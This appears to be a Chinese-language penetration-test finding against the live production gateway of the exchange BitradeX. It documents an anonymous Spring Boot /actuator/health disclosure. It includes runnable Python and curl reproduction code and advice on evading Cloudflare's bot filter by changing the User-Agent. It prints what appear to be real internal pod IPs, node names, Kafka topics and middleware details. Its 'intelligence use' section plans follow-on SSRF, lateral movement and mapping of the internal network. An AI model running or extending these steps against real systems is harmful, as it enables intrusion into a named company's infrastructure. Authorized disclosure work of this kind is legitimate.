# BitradeX 生产网关裸根 /actuator/health 完全匿名全量返回

## 一、结论

`app.bitradex.com`（Cloudflare 前置 → 生产 `gateway-app`）、同构副本 `app.bitradex.ai` 与 `app.bitradex.mobi` 三者的 **裸根** `GET /actuator/health`
在**完全匿名**条件下（无 Authorization、无 Cookie、无 `check_agent`、无任何自定义头/参数）即返回 `200` +
约 1668–1669B 的全量 Spring Boot health 详情，`cf-cache-status: DYNAMIC`（回源实时、非 CDN 缓存）。

泄露内容：

| 组件 | 泄露字段 | 价值 |
|---|---|---|
| kubernetes | podName / podIp / hostIp / nodeName / namespace / serviceAccount / sidecar labels | 内网 pod 段、节点名、sidecar 注入规则 |
| db | database=MySQL | 中间件类型 |
| redis | cluster_size=3、slots_up=16384、slots_fail=0 | Redis Cluster 规模 |
| binders.kafka-common-binder | topicsInUse 4 个、listenerContainers.groupId | 业务/风控链路 topic 与消费组 |
| diskSpace | total / free / threshold | 节点磁盘容量 |

与「普通用户 token + `/v1/<svc>/%61ctuator/health`」那条链的区别：
**本条零凭据、无 `/v1` 前缀、不含 `discoveryComposite`/Eureka 服务清单**；
它泄露的是**当前这一个 gateway pod** 及其中间件依赖，是多副本采样还原内网分布的最低成本入口。

## 二、前置条件

- 目标公网可达（Cloudflare 回源），无需账号、token、Cookie、`check_agent`。
- 执行机有系统/记录代理时必须直连：`curl --noproxy '*'`、python `requests(trust_env=False)` 或 `urllib ProxyHandler({})`。

## 三、请求

### 最小复现（python，强直连）

```python
import urllib.request, json
for host in ("app.bitradex.com", "app.bitradex.ai", "app.bitradex.mobi"):
    req = urllib.request.Request(
        f"https://{host}/actuator/health?_=482913",
        headers={"User-Agent": "python-requests/2.31.0"},   # curl 默认 UA 会被 CF 边缘拦
    )
    op = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    r = op.open(req, timeout=20)
    b = r.read()
    print(host, r.status, len(b), r.headers.get("cf-cache-status"))
    print(json.dumps(json.loads(b), indent=1, ensure_ascii=False))
```

### curl

```bash
curl -sS --noproxy '*' -H 'User-Agent: python-requests/2.31.0' \
  'https://app.bitradex.com/actuator/health?_=482913'
```

### 原始请求包

```http
GET /actuator/health HTTP/1.1
Host: app.bitradex.com
User-Agent: python-requests/2.31.0
Accept: */*
Connection: close
```

## 四、实测回显（2026-11-13 07:35–07:37 UTC 复验）

```json
{
 "status": "UP",
 "components": {
  "binders": {"status": "UP", "components": {"kafka-common-binder": {"status": "UP", "details": {
     "topicsInUse": ["API_STATISTICS","USER_IP_PARSE","USER_TOKEN_INVALID_BEFORE","RISK_OBJ_DISALLOWED_BEHAVIOR"],
     "listenerContainers": [
       {"listenerId": "KafkaConsumerDestination{consumerDestinationName='USER_TOKEN_INVALID_BEFORE'...}",
        "groupId": "gateway-app-75b795ccb4-kk46r", "isRunning": true},
       {"listenerId": "KafkaConsumerDestination{consumerDestinationName='RISK_OBJ_DISALLOWED_BEHAVIOR'...}",
        "groupId": "gateway-app-75b795ccb4-kk46r", "isRunning": true}
     ]}}}},
  "db": {"status": "UP", "details": {"database": "MySQL", "validationQuery": "isValid()"}},
  "diskSpace": {"status": "UP", "details": {"total": 214735761408, "free": 86189727744,
                "threshold": 10485760, "exists": true}},
  "kubernetes": {"status": "UP", "details": {
     "nodeName": "ip-10-18-148-3.ap-northeast-1.compute.internal",
     "podIp": "10.18.152.135", "hostIp": "10.18.148.3", "namespace": "default",
     "podName": "gateway-app-75b795ccb4-kk46r", "serviceAccount": "default", "inside": true,
     "labels": {"app": "gateway-app", "pod-template-hash": "75b795ccb4",
                "sidecar.bitradex.com/cpf.agent.enabled": "true",
                "sidecar.bitradex.com/enabled": "true",
                "sidecar.bitradex.com/jmx.agent.enabled": "true",
                "sidecar.bitradex.com/otel.agent.enabled": "true"}}},
  "livenessState": {"status": "UP"},
  "ping": {"status": "UP"},
  "readinessState": {"status": "UP"},
  "redis": {"status": "UP", "details": {"cluster_size": 3, "slots_up": 16384, "slots_fail": 0}},
  "refreshScope": {"status": "UP"}
 },
 "groups": ["liveness", "readiness"]
}
```

响应头关键项：

```
HTTP/1.1 200 OK
content-type: application/vnd.spring-boot.actuator.v3+json
cf-cache-status: DYNAMIC
content-length: 1668
```

不同时刻/副本采样会拿到不同 pod 坐标，说明可横向还原内网分布：

| 来源 | podName | podIp | hostIp | nodeName |
|---|---|---|---|---|
| finding 原始记录 | gateway-app-75b795ccb4-hrkb2 | 10.18.158.88 | 10.18.145.201 | ip-10-18-145-201.ap-northeast-1.compute.internal |
| 本轮复验 | gateway-app-75b795ccb4-kk46r | 10.18.152.135 | 10.18.148.3 | ip-10-18-148-3.ap-northeast-1.compute.internal |
| finding 1382（.mobi） | gateway-app-75b795ccb4-nlfw9 | 10.18.141.100 | 10.18.129.197 | ip-10-18-129-197.ap-northeast-1.compute.internal |

## 五、判据

三条同时成立才算命中：

1. HTTP `200`，`Content-Length` 约 1.6–1.7KB（1668/1669B）；
2. body 为 `{"status":"UP","components":{...}}`，`components` 中同时出现 `kubernetes` / `redis` / `db` / `binders` 中至少两项；
3. 响应头 `cf-cache-status: DYNAMIC`，且加 `?_=<随机数>` 后内容与长度不变（排除 CDN 缓存与静态页）。

附加确认：`GET /actuator` 索引 `_links` 只有 `self / health / health-path` → 该实例仅注册 health。

## 六、同网关阴性对照（2026-11-13，全部 404）

`/actuator/env`、`/actuator/configprops`、`/actuator/mappings`、`/actuator/beans`、`/actuator/gateway/routes`、
`/actuator/loggers`、`/actuator/metrics`、`/actuator/info`、`/actuator/heapexport`、`/actuator/threadexport`、
`/actuator/prometheus`、`/actuator/shutdown` → 均 404，body 为应用自身 Spring 错误体：

```json
{"timestamp":"...","path":"/actuator/env","status":404,"error":"Not Found","message":null,"requestId":"..."}
```

即请求已进入应用、路由未注册（不是 WAF 拦截）；**拿不到 env/secret/路由表**，不要在这条链上继续试编码变体。

## 七、失败原因对照

| 现象 | 含义 / 处理 |
|---|---|
| `HTTP/1.1 456 <none>` + body 3 字节 `XXX` + `set-cookie: __cf_bm=...` | Cloudflare 边缘 bot 规则拦了 curl 默认 UA，**不是漏洞关闭**；换 `python-requests` / 浏览器 / App UA 重试 |
| 502 空体 / TLS 错误 / ProxyError | 本机代理未关；用 `--noproxy '*'` / `trust_env=False` / `ProxyHandler({})` |
| `{"code":499,"msg":"Illegal request."}` | 打到了 `/v1/<svc>/...` 网关前缀路由（另一条需要 token 的链），本条是裸根路径 |
| 404 且 body 带 `"path":"/actuator/xxx"` | 该实例只注册 health，深端点不可用 |
| 404 且返回 Next.js HTML | 打到了 `www.bitradex.ai` 前端，必须用 `app.` 子域 |
| 200 但 body 仅 `{"status":"UP"}` 无 details | 该副本 `show-details` 配置不同；换域名/副本重试 |

## 八、情报用途

1. 零凭据获得 `10.18.x.0/16` 内网 pod/host 坐标 + 节点名（`ip-10-18-*-*.ap-northeast-1.compute.internal`，指向 AWS 东京区），可作为 server-side request validation / 横向定位的落点清单；
2. `RISK_OBJ_DISALLOWED_BEHAVIOR`、`USER_TOKEN_INVALID_BEFORE`、`USER_IP_PARSE` = 风控与登录态链路 topic，配合 other 条目可推断风控服务行为；
3. Redis `cluster_size=3 / slots 16384` + MySQL 说明网关直接依赖数据中间件，可用于评估后续 server-side request validation 打内网的收益；
4. sidecar 标签（cpf/jmx/otel agent）说明存在统一 sidecar 注入，JMX agent 开启值得作为后续横向留意点；
5. 多点重复采样（每次换副本）即可扩出更多 pod IP，用于补齐内网段。

## 九、第三宿主 app.bitradex.mobi 与登录态扩面（finding 1382，2026-11-15）

- **匿名根路径同构**：`GET /actuator/health`（Host: `app.bitradex.mobi`，零凭据）→ `HTTP 200`、1669B，字段与 .com/.ai 完全一致：
  `topicsInUse=[API_STATISTICS, USER_IP_PARSE, USER_TOKEN_INVALID_BEFORE, RISK_OBJ_DISALLOWED_BEHAVIOR]`、
  `groupId=gateway-app-75b795ccb4-nlfw9`、`db=MySQL`、
  `kubernetes{nodeName=ip-10-18-129-197.ap-northeast-1.compute.internal, podIp=10.18.141.100, hostIp=10.18.129.197, namespace=default, podName=gateway-app-75b795ccb4-nlfw9}`、`diskSpace`。
  ⇒ 同一 Deployment `gateway-app-75b795ccb4` 的不同副本，pod 段已观察 10.18.129/141/145/152/158 等，**多点采样即可拼出内网分布**。
- **暴露面仍只到 health**：`GET /actuator`（索引）→ 200，`_links` 仅 `self / health / health-path`；
  `/actuator/{env,mappings,beans,configprops,loggers,heapexport,gateway/routes}` 全 404（路由未注册，非 WAF 拦截）。
- **登录态扩面（普通用户 accountLevel=1，非 admin）**：`GET /v1/user/actuator/health` 带 Bearer → `200 / 3841B`，
  `binders` 回 **biz-user-impl 的 17 个 topicsInUse**（USER_CMD、USER_MODIFY_LOGIN_PWD、USER_LOCK、USER_UNLOCK_PASS_WORD、SEND_MESSAGE_CMD、USER_MODIFY_GOOGLE_CODE、USER_CENTER_USER_FA_RESET_ANSWER 等）与 `groupId=biz-user-impl`。
- **阴性对照（关键）**：同一路径 `/v1/user/actuator/health` **匿名** → `200 {"code":401,"msg":"Token expire."}`。
  即 user 服务的 health 需要登录，而网关根 `/actuator/health` 的匿名 200 是**网关自身实例**的配置问题，不是「全站 actuator 都匿名」。
- **客户端头**：本条实测不带 `check_agent`/`device` 亦可；带上 `check_agent: app_traffic` / `device: app` 更贴近 App 流量、更稳。

### 服务维度对照表（本条 vs 相邻条目）

| 面 | 凭据 | 路径 | 泄露 |
|---|---|---|---|
| 本条（网关自身） | 无 | `/actuator/health` | 本 pod 的 k8s 坐标 + MySQL/Redis/Kafka(binder) |
| 相邻条目 A | 普通用户 token | `/v1/<svc>/%61ctuator/health` | Eureka 147 个服务名、各服务 pod 坐标与 topic |
| 本条第九节 | 普通用户 token | `/v1/user/actuator/health` | biz-user-impl 17 个内部 topic + groupId |
| 相邻条目 B | 普通用户 token | `/v1/<svc>/%61ctuator/prometheus` | 全量路由/内部 URI、Redis/Mongo 节点 |